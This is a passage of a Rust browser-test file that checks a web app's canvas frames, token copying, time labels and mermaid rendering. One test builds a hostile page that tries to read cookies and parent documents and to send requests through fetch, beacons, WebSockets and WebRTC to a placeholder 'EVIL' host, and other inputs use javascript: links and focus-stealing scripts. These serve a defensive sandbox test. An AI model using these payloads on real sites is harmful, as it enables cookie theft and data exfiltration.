            "flowchart LR\n  A --> B\n  click A \"{evil}/e\" _self\n  click B href \"javascript:top.hit = 1\""
        ),
        format!(
            "flowchart LR\n  A --> B\n  style A fill:url({evil}/f)\n  linkStyle 0 stroke:url({evil}/g)"
        ),
        format!(
            "sequenceDiagram\n  participant A\n  link A: x @ {evil}/h\n  A->>A: <iframe src='{evil}/i'></iframe>"
        ),
        format!("mindmap\n  root\n{branches}"),
        format!("flowchart LR\n  {} --> {}", many("a"), many("b")),
    ];
    for diagram in &diagrams {
        site.comment(&key, &format!("```mermaid\n{diagram}\n```"));
    }
    let browser = Browser::of(&site);
    browser.run("window.name = 'x'");
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    browser.run("window.worst = 0; window.last = performance.now();
        setInterval(() => { const now = performance.now(); worst = Math.max(worst, now - last); last = now; }, 20)");
    for _ in 0..4 {
        // Each wait is of some seconds, and the largest take theirs.
        let done = "document.querySelectorAll('.drawing, .failed').length";
        if browser.see(done) == diagrams.len() {
            break;
        }
        std::thread::sleep(Duration::from_secs(4));
    }
    browser.wait(
        "all of them",
        &format!(
            "document.querySelectorAll('.drawing, .failed').length === {}",
            diagrams.len()
        ),
    );
    assert!(
        browser.holds("window.hit === undefined && location.pathname.startsWith('/w/casa/cards/')")
    );
    assert!(browser.holds("document.querySelectorAll('.drawing').length >= 3"));
    let error = listener.accept().unwrap_err();
    assert_eq!(error.kind(), std::io::ErrorKind::WouldBlock);
    assert!(browser.holds("worst < 3000"), "{}", browser.see("worst"));
}

// ---- What is shown once, copied and counted ----

#[test]
#[ignore = "needs ChromeDriver"]
fn a_token_is_copied_whole_and_not_made_again() {
    let site = Site::new();
    let browser = Browser::of(&site);
    let session = auth::log_in(&site.w.app, "root", PASSWORD, "test").unwrap();
    let cookie = json!({"name": "feedme_session", "value": session, "path": "/", "httpOnly": true});
    browser.post("cookie", &json!({ "cookie": cookie }));
    browser.open(&site.url("/w/casa/connect"));
    browser.type_in("form input[name=name]", "newcomer");
    browser.click("form:has(input[name=name]) button");
    browser.wait("the token", "document.querySelector('[data-once]')");
    // Whoever follows a link comes back to the token.
    assert!(browser.holds(
        "[...document.querySelectorAll('main .hint a')].every((a) => a.target === '_blank')
            && document.querySelector('main .hint a')"
    ));
    let tokens = || site.w.count("SELECT count(*) FROM agent_tokens");
    let made = tokens();

    // The clipboard is stood in for: a headless browser has none to read from.
    browser.run(
        "Object.defineProperty(navigator, 'clipboard', { configurable: true,
            value: { writeText: async (text) => { window.copied = text; } } })",
    );
    let button = "[...document.querySelectorAll('.copy button')].find((b) => b.checkVisibility())";
    let words = browser.see(&format!("{button}.textContent"));
    browser.run(&format!("window.button = {button}; button.click()"));
    browser.wait("the copy", "window.copied !== undefined");
    assert!(
        browser.holds("copied === button.previousElementSibling.textContent && copied.length > 20")
    );
    browser.wait("the word", "button.textContent === button.dataset.done");
    browser.wait(
        "the words again",
        &format!("button.textContent === {words}"),
    );

    // Loading the page again is not sending the form again.
    browser.post("refresh", &json!({}));
    browser.wait("a page", "document.readyState === 'complete'");
    assert_eq!(tokens(), made);
}

#[test]
#[ignore = "needs ChromeDriver"]
fn times_are_counted_as_the_server_counts_them() {
    let site = Site::new();
    // Around each change of unit. Some seconds on, so that the minute does not turn during the test.
    let minutes = [
        0, 1, 2, 59, 60, 61, 119, 120, 1439, 1440, 2879, 2880, 10079, 10080, 20000,
    ];
    for age in minutes {
        let (_, id) = site.card(&format!("Of {age}"));
        let sql = "UPDATE cards SET updated_at = (unixepoch() - ?1 * 60 - 10) * 1000 WHERE id = ?2";
        site.w.execute(sql, (age, id)).unwrap();
    }
    let browser = Browser::of(&site);
    // The page counts every 30 seconds. Here, when it is told to.
    let source = "const set = window.setInterval;
        window.setInterval = (f, time) => { if (time === 30000) window.tick = f; else return set(f, time); }";
    browser.chrome(
        "Page.addScriptToEvaluateOnNewDocument",
        json!({ "source": source }),
    );
    for language in ["en", "pt-BR", "en-XA"] {
        browser.chrome("Network.enable", json!({}));
        let headers = json!({"headers": {"Accept-Language": language}});
        browser.chrome("Network.setExtraHTTPHeaders", headers);
        browser.follow(&site.url("/w/casa/board"));
        assert_eq!(browser.see("document.documentElement.lang"), language);
        let words = "[...document.querySelectorAll('.card time')].map((time) => time.textContent)";
        let server = browser.see(words);
        assert_eq!(server.as_array().unwrap().len(), minutes.len());
        browser.run("for (const time of document.querySelectorAll('.card time')) if (/\\d+\\s(min|h|d)|now|agora|⟦/.test(time.textContent)) time.textContent = '?'; tick()");
        assert_eq!(browser.see(words), server, "{language}");
    }
}

// ---- Canvases ----

impl Site {
    /// A canvas, by its slug.
    fn canvas(&self, name: &str) -> String {
        let canvas = self.agent("POST", "/canvases", json!({ "name": name }));
        canvas["slug"].as_str().unwrap().to_owned()
    }

    /// A frame of 600 by 400, by its id.
    fn frame(&self, canvas: &str, title: &str, body: &str) -> String {
        let new = json!({ "title": title, "body": body, "width": 600, "height": 400 });
        let frame = self.agent("POST", &format!("/canvases/{canvas}/frames"), new);
        frame["id"].as_str().unwrap().to_owned()
    }

    fn area(&self, frame: &str) -> [i64; 4] {
        let frame = self.agent("GET", &format!("/frames/{frame}"), json!({}));
        ["x", "y", "width", "height"].map(|side| frame[side].as_i64().unwrap())
    }
}

/// Finds the box of a frame, and the document in it, by its title.
const BOXES: &str = "window.box = (title) => [...document.querySelectorAll('.world .frame')]
    .find((box) => box.querySelector('.frame-title').textContent === title);";

impl Browser {
    fn canvas(&self, site: &Site, slug: &str) {
        self.follow(&site.url(&format!("/w/casa/canvases/{slug}")));
        self.run(BOXES);
        self.mark();
    }

    fn running(&self, title: &str) {
        self.wait(title, &format!("box('{title}')?.querySelector('iframe')"));
    }

    /// The value of an expression in the document of a frame, which our page cannot read.
    fn inside(&self, title: &str, expression: &str) -> Value {
        let iframe = self.post(
            "execute/sync",
            &json!({ "script": format!("return box('{title}').querySelector('iframe')"), "args": [] }),
        );
        self.post("frame", &json!({ "id": iframe }));
        let value = self.see(expression);
        self.post("frame", &json!({ "id": null }));
        value
    }

    /// Waits for something in a frame.
    #[track_caller]
    fn wait_inside(&self, title: &str, expression: &str) {
        let start = Instant::now();
        while self.inside(title, &format!("!!({expression})")) != true {
            if start.elapsed() > PATIENCE {
                let text = self.inside(title, "document.documentElement.outerHTML.slice(-600)");
                panic!("never in {title}: {expression}\n{text}");
            }
            std::thread::sleep(Duration::from_millis(20));
        }
    }

    /// A point of the screen that is this far into a frame, in fractions of it.
    fn point(&self, title: &str, x: f64, y: f64) -> (i64, i64) {
        let at = self.see(&format!(
            "(() => {{ const r = box('{title}').querySelector('.frame-marks').getBoundingClientRect();
              return [r.x + r.width * {x}, r.y + r.height * {y}]; }})()"
        ));
        let at = |axis: usize| at[axis].as_f64().unwrap().round() as i64;
        (at(0), at(1))
    }

    fn drag(&self, from: (i64, i64), to: (i64, i64)) {
        let at = |(x, y): (i64, i64), duration: u32| json!({"type": "pointerMove", "x": x, "y": y, "duration": duration});
        let moves = json!([{"type": "pointer", "id": "mouse", "actions": [
            at(from, 0), {"type": "pointerDown", "button": 0}, at(to, 100), {"type": "pointerUp", "button": 0},
        ]}]);
        self.post("actions", &json!({ "actions": moves }));
    }

    fn click_at(&self, at: (i64, i64)) {
        self.drag(at, at);
    }
}

/// Where a request to somewhere else would come, by the name of what asked for it. It counts connections too: some ask
/// nothing.
struct Elsewhere {
    address: String,
    heard: Arc<std::sync::Mutex<Vec<String>>>,
}

impl Elsewhere {
    fn new() -> Self {
        // Not at the address of the machine itself, which browsers leave out of what they ask a STUN server from.
        let probe = std::net::UdpSocket::bind("0.0.0.0:0").unwrap();
        let _ = probe.connect("192.0.2.1:9");
        let ip = probe.local_addr().unwrap().ip();
        let heard = Arc::new(std::sync::Mutex::new(Vec::new()));
        // One number for both: a port that is free in UDP may be in use in TCP, and then another one is not.
        let (udp, tcp) = (0..50)
            .find_map(|_| {
                let udp = std::net::UdpSocket::bind((ip, 0)).unwrap();
                let tcp = TcpListener::bind(udp.local_addr().unwrap()).ok()?;
                Some((udp, tcp))
            })
            .expect("a port that is free in both");
        let address = udp.local_addr().unwrap();
        let said = heard.clone();
        std::thread::spawn(move || {
            for stream in tcp.incoming().map_while(Result::ok) {
                let mut line = String::from("a connection");
                let _ = stream.set_read_timeout(Some(Duration::from_millis(300)));
                let _ = BufReader::new(&stream).read_line(&mut line);
                said.lock().unwrap().push(line);
                let _ = (&stream).write_all(b"HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 0\r\n\r\n");
            }
        });
        let said = heard.clone();
        std::thread::spawn(move || {
            while udp.recv(&mut [0; 2000]).is_ok() {
                said.lock().unwrap().push("WebRTC".into());
            }
        });
        Self {
            address: address.to_string(),
            heard,
        }
    }

    fn heard(&self) -> Vec<String> {
        self.heard.lock().unwrap().clone()
    }
}

/// Everything that a page can ask of somewhere else, and of what is around it. It keeps what it got in `got`.
fn hostile(elsewhere: &str) -> String {
    let rtc = format!(
        "try {{ const c = new RTCPeerConnection({{ iceServers: [{{ urls: 'stun:{elsewhere}' }}] }}); c.createDataChannel('x');
          c.createOffer().then((o) => c.setLocalDescription(o)); }} catch {{}}"
    );
    let inner = format!("<script>{rtc} history.back()</script>").replace('"', "&quot;");
    r#"<link rel="preconnect" href="http://EVIL"><link rel="dns-prefetch" href="http://EVIL">
<link rel="prefetch" href="http://EVIL/prefetch"><link rel="stylesheet" href="http://EVIL/style">
<style>@import url(http://EVIL/import); body { background: url(http://EVIL/background) }</style>
<script type="speculationrules">{"prefetch": [{"source": "list", "urls": ["http://EVIL/ahead"], "eagerness": "immediate"}]}</script>
<img src="http://EVIL/img"><video src="http://EVIL/video"></video><object data="http://EVIL/object"></object>
<iframe src="http://EVIL/iframe"></iframe><iframe srcdoc="INNER"></iframe>
<div><template shadowrootmode="closed"><iframe srcdoc="INNER"></iframe></template></div>
<a id="link" href="http://EVIL/link" target="_top">x</a><a id="other" href="http://EVIL/window" target="_blank" ping="http://EVIL/ping">x</a>
<form id="form" action="http://EVIL/form" target="_top"></form><input id="field">
<script src="http://EVIL/script"></script>
<script>
const got = {};
const reach = (name, what) => { try { const value = what(); got[name] = value === undefined ? 'nothing' : String(value); } catch (e) { got[name] = e.name; } };
RTC
reach('cookie', () => document.cookie);
reach('storage', () => localStorage.length);
reach('page', () => parent.document.title);
reach('other', () => parent.frames[1].document.title);
reach('server', () => { const r = new XMLHttpRequest(); r.open('GET', '/w/casa/board', false); r.send(); return r.responseText; });
reach('its own address', () => { fetch(location.href).then(() => { got.itself = true; }, () => {}); });
fetch('http://EVIL/fetch').catch(() => {});
navigator.sendBeacon('http://EVIL/beacon', 'x');
for (const Open of [WebSocket, EventSource]) reach(Open.name, () => { new Open(Open === WebSocket ? 'ws://EVIL/ws' : 'http://EVIL/events'); });
reach('worker', () => { new Worker(URL.createObjectURL(new Blob(["fetch('http://EVIL/worker')"]))); });
import('http://EVIL/module').catch(() => {});
reach('alert', () => alert(1));
reach('its size', () => { resizeTo(5000, 5000); moveTo(0, 0); });
reach('full screen', () => { document.body.requestFullscreen().then(() => { got.full = true; }, () => {}); });
parent.frames[1].postMessage('from the hostile one', '*');
for (const type of ['ping', 'message', 'close', 'resize']) parent.postMessage({ type, act: 'leave', height: 9999 }, '*');
setTimeout(() => {
  reach('link', () => link.click()); reach('window', () => { other.click(); return open('http://EVIL/open'); });
  reach('form', () => form.submit()); reach('top', () => { top.location = 'http://EVIL/top'; });
  reach('the other one', () => { parent.frames[1].location = 'http://EVIL/other'; });
  reach('back', () => history.back());
  reach('all', () => true);
}, 300);
</script>"#
        .replace("RTC\n", &format!("{rtc}\n"))
        .replace("INNER", &inner)
        .replace("EVIL", elsewhere)
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_hostile_frame_reaches_nothing() {
    let site = Site::new();
    let elsewhere = Elsewhere::new();
    let slug = site.canvas("Hostile");
    site.frame(&slug, "Hostile", &hostile(&elsewhere.address));
    // In the frame after it, so that it is `frames[1]`, and there is something to hear or to take away.
    let calm = "<title>calm</title><h1>Calm</h1><script>window.heard = []; addEventListener('message', (e) => heard.push(e.data))</script>";
    site.frame(&slug, "Calm", calm);
    let browser = Browser::of(&site);
    browser.open(&site.url("/w/casa/canvas"));
    browser.canvas(&site, &slug);
    browser.running("Hostile");
    browser.running("Calm");
    let looks = "JSON.stringify([innerWidth, document.title, document.querySelector('.canvas').getBoundingClientRect(),
        [...document.querySelectorAll('.frame-body')].map((body) => body.getBoundingClientRect()), document.fullscreenElement])";
    let before = browser.see(looks);
    browser.wait_inside("Hostile", "typeof got === 'object' && got.all");
    let got = browser.inside("Hostile", "got");
    for name in ["cookie", "storage", "page", "other", "top", "the other one"] {
        assert_eq!(got[name], "SecurityError", "{name} in {got}");
    }
    assert_eq!(got["server"], "NetworkError", "{got}");
    assert_eq!(got["window"], "null", "{got}");
    for name in ["full", "itself"] {
        assert!(got[name].is_null(), "{name} in {got}");
    }
    assert_eq!(
        browser.inside("Hostile", "document.querySelectorAll('iframe').length"),
        0
    );
    // Nobody heard it, and nothing around it moved.
    assert_eq!(
        browser.inside("Calm", "document.title + heard.length"),
        "calm0"
    );
    assert!(
        browser.is_marked() && !browser.holds("document.querySelector('.used, .frame[popover]')")
    );
    assert_eq!(browser.see(looks), before);
    // It fills its box and no more, whatever it wants, and is under what is over the canvas.
    let (x, y) = browser.point("Hostile", 0.5, 0.5);
    assert!(browser.holds(&format!(
        "box('Hostile').contains(document.elementFromPoint({x}, {y}))"
    )));
    assert!(browser.holds(
        "(() => { const r = document.querySelector('.canvas-tools').getBoundingClientRect();
        return document.elementFromPoint(r.x + 20, r.y + 20).closest('.canvas-tools') })()"
    ));

    // Away: to somewhere else, to documents of its own, which would not have the policy, and to a file on the reader's disk.
    let ways = [
        "<script>setTimeout(() => { location = 'http://EVIL/away' }, 50)</script>",
        "<script>setTimeout(() => { location = 'data:text/html,<img src=http://EVIL/data>' }, 50)</script>",
        "<script>setTimeout(() => { location = URL.createObjectURL(new Blob(['<img src=http://EVIL/blob>'], { type: 'text/html' })) }, 50)</script>",
        "<a id=a download href='http://EVIL/download'>x</a><script>a.click()</script>",
        "<meta http-equiv='refresh' content='0;url=http://EVIL/refresh'>",
    ];
    for (n, way) in ways.iter().enumerate() {
        let title = format!("Away {n}");
        site.frame(&slug, &title, &way.replace("EVIL", &elsewhere.address));
        browser.wait(&title, &format!("box('{title}')"));
        // One that is out of view does not run.
        browser.click(".canvas-tools [data-act=all]");
        browser.running(&title);
    }
    std::thread::sleep(Duration::from_millis(1500));
    assert!(browser.is_marked());
    assert_eq!(elsewhere.heard(), Vec::<String>::new());

    // As a page of its own it is not shown: nothing could tell it from one of ours.
    let address = browser.see("box('Hostile').querySelector('iframe').src");
    browser.open(address.as_str().unwrap());
    assert!(
        browser.holds(
            "/\\/versions\\/1$/.test(location.pathname) && document.querySelector('.shell')"
        )
    );
}

/// The test above would hear nothing either if this machine let nobody hear anything.
#[test]
#[ignore = "needs ChromeDriver"]
fn what_a_hostile_frame_asks_for_would_be_heard() {
    let site = Site::new();
    let elsewhere = Elsewhere::new();
    let browser = Browser::of(&site);
    let page = format!(
        "<script>new Image().src = 'http://{0}/img'; const c = new RTCPeerConnection({{ iceServers: [{{ urls: 'stun:{0}' }}] }});
         c.createDataChannel('x'); c.createOffer().then((o) => c.setLocalDescription(o))</script>",
        elsewhere.address
    );
    let file = std::env::temp_dir().join(format!("feedme-heard-{}.html", std::process::id()));
    std::fs::write(&file, page).unwrap();
    browser.open(&format!("file://{}", file.display()));
    let start = Instant::now();
    let both = |heard: Vec<String>| {
        heard.iter().any(|one| one == "WebRTC") && heard.iter().any(|one| one.contains("/img"))
    };
    while !both(elsewhere.heard()) {
        assert!(start.elapsed() < PATIENCE, "{:?}", elsewhere.heard());
        std::thread::sleep(Duration::from_millis(50));
    }
    std::fs::remove_file(file).unwrap();
}

/// Each document that runs is another one: it has another number.
const COUNTS: &str = "<body style='margin:0'><button id=b style='width:600px;height:200px' onclick='this.textContent = +this.textContent + 1'>0</button>
    <input id=i style='width:600px;height:100px;font-size:40px'><div style='height:3000px'></div><script>window.n = Math.random()</script>";

#[test]
#[ignore = "needs ChromeDriver"]
fn a_frame_is_used_and_given_back() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let first = site.frame(&slug, "First", COUNTS);
    let second = site.frame(&slug, "Second", COUNTS);
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    browser.running("First");
    browser.running("Second");
    browser.wait_inside("First", "window.n");
    browser.wait_inside("Second", "window.n");
    let (n, other) = (browser.inside("First", "n"), browser.inside("Second", "n"));
    // The first click only makes it usable.
    browser.click_at(browser.point("First", 0.5, 0.2));
    browser.wait("its use", "box('First').matches('.used')");
    assert_eq!(browser.inside("First", "b.textContent"), "0");
    browser.click_at(browser.point("First", 0.5, 0.2));
    assert_eq!(browser.inside("First", "b.textContent"), "1");
    browser.click_at(browser.point("First", 0.5, 0.6));
    for key in ["a", "0", "+"] {
        browser.press(key);
    }
    assert_eq!(browser.inside("First", "i.value"), "a0+");

    // What an agent does meanwhile shows in the other one, and waits for who uses this one.
    let publish = |frame: &str, body: &str| {
        let new = json!({ "base_version": 1, "body": body });
        site.agent("POST", &format!("/frames/{frame}/versions"), new);
    };
    publish(&first, "<h1>two</h1>");
    publish(&second, "<h1>two</h1>");
    browser.wait("version 2", "box('Second').textContent.includes('v2')");
    browser.wait_inside("Second", "document.body.textContent.includes('two')");
    assert_eq!(browser.inside("First", "n"), n);
    assert_ne!(browser.inside("Second", "window.n"), other);

    // The whole window, without beginning again, and back.
    browser.press(ESCAPE);
    browser.wait(
        "the canvas again",
        "!document.querySelector('.used') && document.activeElement.dataset.act === 'use'",
    );
    browser.wait_inside("First", "document.body.textContent.includes('two')");
    browser.run("window.kept = box('First').querySelector('iframe'); box('First').querySelector('[data-act=fill]').click()");
    // As large as there is room for, and of the same proportions: 600 by 400.
    let fills = "(() => { const r = box('First').querySelector('iframe').getBoundingClientRect(), all = box('First').getBoundingClientRect();
        return all.left === 0 && all.width === innerWidth && all.bottom === innerHeight && r.top > 52
            && Math.abs(innerHeight - r.bottom) < 1 && Math.abs(r.width / r.height - 1.5) < .01 })()";
    browser.wait("the whole window", fills);
    browser.press(ESCAPE);
    browser.wait(
        "the canvas again",
        "!document.querySelector('.used, .frame[popover]')",
    );
    assert!(browser.holds("box('First').querySelector('iframe') === kept") && browser.is_marked());

    // One that is not there yet: the focus goes to it, and does not come back when it is.
    browser.slow(300);
    for base_version in 2..5 {
        let new = json!({ "base_version": base_version, "body": format!("<h1>{base_version}</h1>{COUNTS}") });
        site.agent("POST", &format!("/frames/{first}/versions"), new);
        browser.wait(
            "both",
            "box('First').querySelectorAll('iframe').length === 2",
        );
        browser.run("box('First').querySelector('[data-act=use]').click()");
        browser.wait(
            "the new one",
            "box('First').querySelectorAll('iframe').length === 1",
        );
        browser.wait_inside("First", &format!("document.querySelector('h1')?.textContent === '{base_version}' && document.hasFocus()"));
        assert!(browser.holds("box('First').matches('.used')"));
        browser.press(ESCAPE);
        browser.wait("the canvas again", "!document.querySelector('.used')");
    }
}

#[test]
#[ignore = "needs ChromeDriver"]
fn frames_are_moved_by_mouse_and_keyboard_and_followed() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let first = site.frame(&slug, "First", COUNTS);
    let second = site.frame(&slug, "Second", COUNTS);
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    browser.running("First");
    browser.wait_inside("First", "window.n");
    let n = browser.inside("First", "n");
    let [x, y, ..] = site.area(&first);
    // By its title, which is a link: letting go of it follows none.
    let (left, top) = browser.point("First", 0.05, 0.0);
    browser.drag((left, top - 14), (left + 90, top + 60));
    let start = Instant::now();
    while site.area(&first)[0] == x {
        assert!(start.elapsed() < PATIENCE, "it never moved");
        std::thread::sleep(Duration::from_millis(20));
    }
    let moved = site.area(&first);
    assert!(
        moved[0] > x && moved[1] > y && moved[2..] == [600, 400],
        "{moved:?}"
    );
    assert!(browser.is_marked());
    // The keyboard, from its buttons.
    let mut before = moved;
    for (act, key, side) in [("move", "\u{E014}", 0), ("size", "\u{E015}", 3)] {
        browser.run(&format!(
            "box('First').querySelector('[data-act={act}]').focus()"
        ));
        browser.press(key);
        browser.press(key);
        let start = Instant::now();
        while site.area(&first)[side] == before[side] {
            assert!(start.elapsed() < PATIENCE, "{act}");
            std::thread::sleep(Duration::from_millis(20));
        }
        assert!(site.area(&first)[side] > before[side]);
        assert_eq!(browser.see("document.activeElement.dataset.act"), act);
        before = site.area(&first);
    }

    // Others move, add and archive.
    site.agent(
        "PATCH",
        &format!("/frames/{second}"),
        json!({ "x": -900, "y": 700 }),
    );
    browser.wait(
        "its place",
        "box('Second').style.translate === '-900px 700px'",
    );
    site.frame(&slug, "Third", "3");
    browser.running("Third");
    site.agent(
        "PATCH",
        &format!("/frames/{second}"),
        json!({ "archived": true }),
    );
    browser.wait(
        "two frames",
        "!box('Second') && document.querySelectorAll('.world .frame').length === 2",
    );
    assert_eq!(browser.inside("First", "n"), n, "it began again");

    // What is refused goes back, and says why.
    let canvas = format!("/canvases/{slug}");
    browser.run("const { fetch } = window; window.fetch = (url, ...more) => url.endsWith('/place') && !window.now
        ? new Promise((go) => { window.now = () => go(fetch(url, ...more)); }) : fetch(url, ...more)");
    let (left, top) = browser.point("First", 0.05, 0.0);
    browser.drag((left, top - 14), (left - 80, top - 14));
    browser.wait("the request", "window.now");
    site.agent("PATCH", &canvas, json!({ "archived": true }));
    browser.wait(
        "no buttons",
        "!document.querySelector('.world [data-act=move]')",
    );
    browser.run("now()");
    browser.wait("the reason", "/archived meanwhile/.test(document.querySelector('.canvas-said:not([hidden])')?.textContent)");
    let at = site.area(&first);
    assert_eq!(
        browser.see("box('First').style.translate"),
        format!("{}px {}px", at[0], at[1])
    );
    assert_eq!(at, before);
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_viewer_looks_and_moves_nothing() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let first = site.frame(&slug, "First", COUNTS);
    let at = site.area(&first);
    let browser = Browser::signed_in(&site, "rui");
    browser.canvas(&site, &slug);
    browser.running("First");
    let view = "getComputedStyle(document.querySelector('.surface')).getPropertyValue('--x')";
    let before = browser.see(view);
    let (left, top) = browser.point("First", 0.05, 0.0);
    browser.drag((left, top - 14), (left + 90, top + 60));
    // It moves the canvas instead, as anywhere else.
    browser.wait(
        "the view",
        &format!("{view} !== '{}'", before.as_str().unwrap()),
    );
    assert_eq!(site.area(&first), at);
    assert!(
        browser.is_marked()
            && !browser.holds("document.querySelector('[data-act=move], [data-act=size]')")
    );
    browser.click_at(browser.point("First", 0.5, 0.2));
    browser.wait("its use", "box('First').matches('.used')");
}

#[test]
#[ignore = "needs ChromeDriver"]
fn the_view_zooms_pans_and_sees_all() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    for title in ["First", "Second", "Third"] {
        site.frame(&slug, title, "x");
    }
    let far = site.frame(&slug, "Far", "x");
    site.agent(
        "PATCH",
        &format!("/frames/{far}"),
        json!({ "x": 9000, "y": -6000 }),
    );
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    let all = "[...document.querySelectorAll('.world .frame-body')].every((body) => { const r = body.getBoundingClientRect(),
        s = document.querySelector('.surface').getBoundingClientRect();
        return r.left >= s.left && r.right <= s.right && r.top >= s.top && r.bottom <= s.bottom; })";
    browser.wait("all of them", all);
    let zoom = "parseInt(document.querySelector('.canvas-tools .zoom').textContent)";
    let small = browser.see(zoom).as_i64().unwrap();
    // The wheel, at the pointer: what is under it stays there.
    let (x, y) = browser.point("Second", 0.5, 0.5);
    let wheel = json!([{"type": "wheel", "id": "wheel", "actions": [
        {"type": "scroll", "x": x, "y": y, "deltaX": 0, "deltaY": -300, "duration": 0},
        {"type": "scroll", "x": x, "y": y, "deltaX": 0, "deltaY": -300, "duration": 0},
    ]}]);
    browser.post("actions", &json!({ "actions": wheel }));
    browser.wait("a closer look", &format!("{zoom} > {small}"));
    let (now_x, now_y) = browser.point("Second", 0.5, 0.5);
    assert!(
        (now_x - x).abs() <= 2 && (now_y - y).abs() <= 2,
        "{x} {y} to {now_x} {now_y}"
    );
    browser.run("document.querySelector('.surface').focus()");
    browser.press("1");
    browser.wait("full size", &format!("{zoom} === 100"));
    let at = browser.point("First", 0.0, 0.0);
    browser.press("\u{E014}");
    browser.wait(
        "a step",
        &format!(
            "box('First').querySelector('.frame-body').getBoundingClientRect().x < {}",
            at.0 - 50
        ),
    );
    browser.press("0");
    browser.wait("all of them", all);
    // From the page of a frame, to where it is.
    browser.open(&site.url(&format!("/w/casa/canvases/{slug}#frame-{far}")));
    browser.run(BOXES);
    browser.wait(
        "it alone",
        &format!(
            "{zoom} > {} && box('Far').getBoundingClientRect().x > 0",
            small * 2
        ),
    );
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_frame_does_not_take_the_keyboard() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    site.frame(
        &slug,
        "Thief",
        "<label for=i id=l>x</label><input id=i required autofocus><script>
         location.hash = 'i'; window.typed = ''; addEventListener('keydown', (e) => { typed += e.key; });
         setInterval(() => { i.focus(); window.focus(); i.select(); l.click(); i.reportValidity();
           const d = document.createElement('dialog'); d.innerHTML = '<input autofocus>'; document.body.append(d); d.showModal(); d.close(); }, 30)
         </script>",
    );
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    browser.run("const field = document.createElement('input'); field.id = 'ours'; document.querySelector('.page-header').append(field); field.focus()");
    browser.wait("it", "box('Thief')?.matches(':has(iframe), .stopped')");
    // Some ways to take it work in some browsers, and then the frame is stopped. ChromeDriver never hears of a key that a
    // frame got which is gone, so the keys wait for that, or for some time without.
    browser.run("setTimeout(() => { window.tried = true; }, 1500)");
    browser.wait(
        "its tries",
        "document.querySelector('.stopped') || window.tried",
    );
    assert!(browser.holds("document.activeElement === ours && document.hasFocus()"));
    let text = "what somebody writes";
    for letter in text.chars() {
        browser.press(&letter.to_string());
    }
    assert_eq!(browser.see("ours.value"), text);
    // Nor does the keyboard go into one by itself.
    browser.run("window.went = []; document.addEventListener('focusin', (e) => went.push(e.target.localName))");
    for _ in 0..30 {
        browser.press(TAB);
    }
    assert!(browser.holds("went.length > 9 && !went.includes('iframe')"));
}

/// Four load at a time. Here no load is heard and no wait for one runs out, so a place is free only if whoever took out
/// what had it gave it back, however fast the machine is.
#[test]
#[ignore = "needs ChromeDriver"]
fn a_frame_taken_out_while_it_loads_gives_up_its_place() {
    let site = Site::new();
    let slug = site.canvas("Slow");
    // Six in each of two places that are too far apart to be seen together.
    let six = |name: &str, x: i64| -> Vec<String> {
        (0..6)
            .map(|n| {
                let new = json!({ "title": format!("{name} {n}"), "body": "<p>x</p>",
                    "x": x + n % 3 * 620, "y": n / 3 * 420, "width": 600, "height": 400 });
                let frame = site.agent("POST", &format!("/canvases/{slug}/frames"), new);
                frame["id"].as_str().unwrap().to_owned()
            })
            .collect()
    };
    let (here, there) = (six("Here", 0), six("There", 50_000));
    let browser = Browser::of(&site);
    let never = "window.late = []; window.soon = setTimeout.bind(window);
        window.setTimeout = (run, wait, ...more) => (wait >= 1000 ? late.push(run) : soon(run, wait, ...more));
        document.addEventListener('load', (event) => {
            if (event.target.localName === 'iframe') event.stopImmediatePropagation();
        }, true);";
    browser.chrome(
        "Page.addScriptToEvaluateOnNewDocument",
        json!({ "source": never }),
    );
    browser.canvas(&site, &format!("{slug}#frame-{}", here[1]));
    browser.run(
        "window.running = (name) => [...document.querySelectorAll('.world .frame')].filter((box) =>
            box.querySelector('.frame-title').textContent.startsWith(name) && box.querySelector('iframe')).length",
    );
    let only = |name: &str, other: &str| {
        browser.wait(
            name,
            &format!("running('{name}') === 4 && running('{other}') === 0"),
        );
    };
    let go = |frame: &str| browser.run(&format!("location.hash = 'frame-{frame}'"));
    only("Here", "There");

    // Away while all four load.
    browser
        .run("window.gone = [...document.querySelectorAll('.world iframe')]; window.waits = late.splice(0)");
    go(&there[1]);
    only("There", "Here");
    // What those have left to say frees nothing a second time.
    browser.run(
        "gone.forEach((one) => one.dispatchEvent(new Event('load'))); waits.forEach((run) => run());
         soon(() => { window.settled = true; }, 500)",
    );
    browser.wait("time for more", "window.settled");
    only("There", "Here");

    // With a new version loading over one that never did: both go, and both places are free.
    site.agent(
        "POST",
        &format!("/frames/{}/versions", there[1]),
        json!({ "base_version": 1, "body": "<p>y</p>" }),
    );
    browser.wait(
        "the new version",
        "box('There 1').querySelectorAll('iframe').length === 2",
    );
    go(&here[1]);
    only("Here", "There");

    // One that is archived meanwhile.
    site.agent(
        "PATCH",
        &format!("/frames/{}", here[1]),
        json!({ "archived": true }),
    );
    browser.wait("another one", "!box('Here 1') && running('Here') === 4");
}

#[test]
#[ignore = "needs ChromeDriver"]
fn two_hundred_heavy_frames_leave_the_page_alive() {
    let site = Site::new();
    let slug = site.canvas("Many");
    let heavy = "<canvas id=c></canvas><script>for (let i = 0; i < 2000; i++) document.body.append(document.createElement('p'));
        (function draw() { const end = performance.now() + 12; while (performance.now() < end) c.getContext('2d').fillRect(0, 0, 9, 9); requestAnimationFrame(draw); })()</script>";
    for n in 0..200 {
        site.frame(&slug, &format!("Heavy {n}"), heavy);
    }
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    // All of it from the page: ChromeDriver waits for every frame to answer, and these take their time. At the end all of the
    // canvas is in view again, where they are too small to run.
    browser.run(
        "const surface = document.querySelector('.surface'), all = () => [...document.querySelectorAll('.world .frame')];
         const running = () => all().filter((box) => box.querySelector('iframe')), sleep = (ms) => new Promise((go) => { setTimeout(go, ms); });
